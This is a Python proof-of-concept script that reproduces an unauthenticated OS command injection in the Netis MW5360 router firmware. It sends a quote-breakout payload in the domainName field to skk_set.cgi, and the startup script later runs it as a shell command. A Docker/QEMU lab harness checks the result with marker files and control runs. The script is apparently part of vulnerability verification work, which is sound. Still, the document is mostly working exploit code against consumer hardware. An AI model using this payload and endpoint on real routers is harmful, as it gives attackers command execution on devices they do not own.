#!/usr/bin/env python3
"""VULN-mw5360-81 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the MIB field domainName, executed by cscripts startup.sh (CWE-78).

Vendor /bin/script/*.sh are symlinks to the vendor ELF /bin/script/cscripts
(MIPS32-LE, uClibc, 173 KB).  Invoked as startup.sh (by /etc/init.d/rcS at
boot) it runs call_startup (0x4112c0):

    apmib_get(0x15c, &firstSetup)      ; 0x411404
    apmib_get(0x159, domainName)       ; 0x411424  (32-byte string, oid 0x159)
    RunSystemCmd("echo '%s' > %s", domainName,
                 "/proc/rtl_dnstrap/domain_name");   ; 0x41145c (startup.c 0x2c0)

The value is pasted inside single quotes; a single quote in domainName ends
the quoted string and the rest is parsed by /bin/sh (which RunSystemCmd hands
the formatted command to).  A payload such as  ';ls>/tmp/w7d81;#  therefore
runs `ls > /tmp/w7d81`.

The setter is the unauthenticated skk_set.cgi loop_set write
(time_set=1&domainName=<payload>); the value lands in MIB oid 0x159.  It is
executed when the device boots (/etc/init.d/rcS line 50 runs
`/bin/script/startup.sh $restore_tag &`); an unauthenticated attacker can also
force a reboot through the same skk_set handler (VULN-mw5360-36 documents the
reboot_set path).

LAB NOTE: inside this Docker lab the vendor ELF /bin/script/startup.sh cannot
be executed by /bin/sh (its e_ident[8] is 1 while the qemu-mipsel binfmt
magic requires 0).  The PoC therefore invokes the very same script the way
rcS does, directly under /qemu-mipsel-static:

    docker exec <container> /hostbin/busybox timeout 8 \
        /qemu-mipsel-static /bin/script/startup.sh 1

('/bin/script/startup.sh 1' is rcS line 16 restore_tag=1; the injected echo
has already run before the script's tty-probing loop, so busybox timeout 8
is enough.)

Checks (all must hold for PASS):
  1. baseline: /tmp/w7d81 does not exist yet;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign domainName=netis.cc -> ["SUCCESS"], startup.sh -> no file;
  4. control: payload stored via skk_set but startup.sh not run -> no file;
  4b. skk_get reflects domainName == the payload (the field really is oid 0x159);
  5. trigger: startup.sh runs -> /tmp/w7d81 exists and holds the $(ls) listing
     (contains "etc" and "web" lines).

Usage:
    python3 poc/vuln-mw5360-81-cmdinj-startup-domainname.py --target http://127.0.0.1:56538
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-81-cmdinj-startup-domainname.py --target 127.0.0.1 --port 56538
"""
import argparse
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"
MARKER = "/tmp/w7d81"
SCRIPT = "/bin/script/startup.sh"
QEMU = "/qemu-mipsel-static"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def payload():
    """Break out of echo '<domainName>' with a single quote."""
    return "';ls>" + MARKER + ";#"


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "request failed: %s" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh, timeout=30):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=timeout)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def run_startup(container):
    """Lab workaround: run the vendor script the way rcS does (argv 1 = restore_tag)."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "timeout", "8",
                            QEMU, SCRIPT, "1"], capture_output=True, timeout=60)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def read_marker(container):
    rc, out = dexe(container, "cat %s 2>/dev/null || true" % MARKER)
    return out


def post_domain(base, value):
    body = urllib.parse.urlencode({"time_set": "1", "domainName": value}).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    n = nonce()
    print("target=%s nonce=%s" % (base, n or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()

    # 1) baseline: marker must not exist yet
    out = read_marker(container)
    checks.add("baseline: %s does not exist yet" % MARKER,
               out == "", "marker content len=%d" % len(out))

    # 2) unauthenticated
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # 3) control: benign domainName -> SUCCESS, startup.sh -> no marker
    st, body = post_domain(base, "netis.cc")
    rc, sout = run_startup(container)
    out = read_marker(container)
    checks.add("control: benign domainName=netis.cc -> SUCCESS, startup.sh writes no marker",
               st == 200 and "SUCCESS" in body and out == "",
               "HTTP %d body=%r marker_len=%d" % (st, body.strip()[:40], len(out)))

    # 4) control: payload stored but startup.sh not run yet
    pl = payload()
    if len(pl) >= 32:
        print("[FAIL] payload too long for the 32-byte domainName field: %d" % len(pl))
        finish("FAIL", "payload too long: %d >= 32" % len(pl))
    st, body = post_domain(base, pl)
    out = read_marker(container)
    checks.add("control: payload stored in MIB but startup.sh not run -> no marker",
               st == 200 and "SUCCESS" in body and out == "",
               "HTTP %d body=%r marker_len=%d" % (st, body.strip()[:40], len(out)))

    # 4b) skk_get reflects domainName == payload
    st, body = http_request(base + "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=time")
    checks.add("domainName in MIB equals the payload (skk_get app=time)",
               ('"domainName":"' + pl + '"') in body,
               "HTTP %d payload=%r" % (st, pl))

    # 5) trigger: run startup.sh 1 -> echo '...' > /proc/rtl_dnstrap/domain_name
    rc, sout = run_startup(container)
    out = read_marker(container)
    lines = [x for x in out.splitlines() if x.strip()]
    ok_listing = ("etc" in lines and "web" in lines)
    checks.add("trigger: startup.sh ran the injected ls -> marker holds the listing",
               ok_listing, "marker lines=%r" % (lines[:6],))

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauth POST %s time_set=1&domainName=<payload> wrote MIB oid 0x159; the value breaks out of "
          "echo '%%s' > /proc/rtl_dnstrap/domain_name in cscripts startup.sh call_startup 0x41145c: "
          "marker %s exists with ls listing; benign and no-trigger controls wrote no marker; login_flag=0"
          % (SET_PATH, MARKER))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
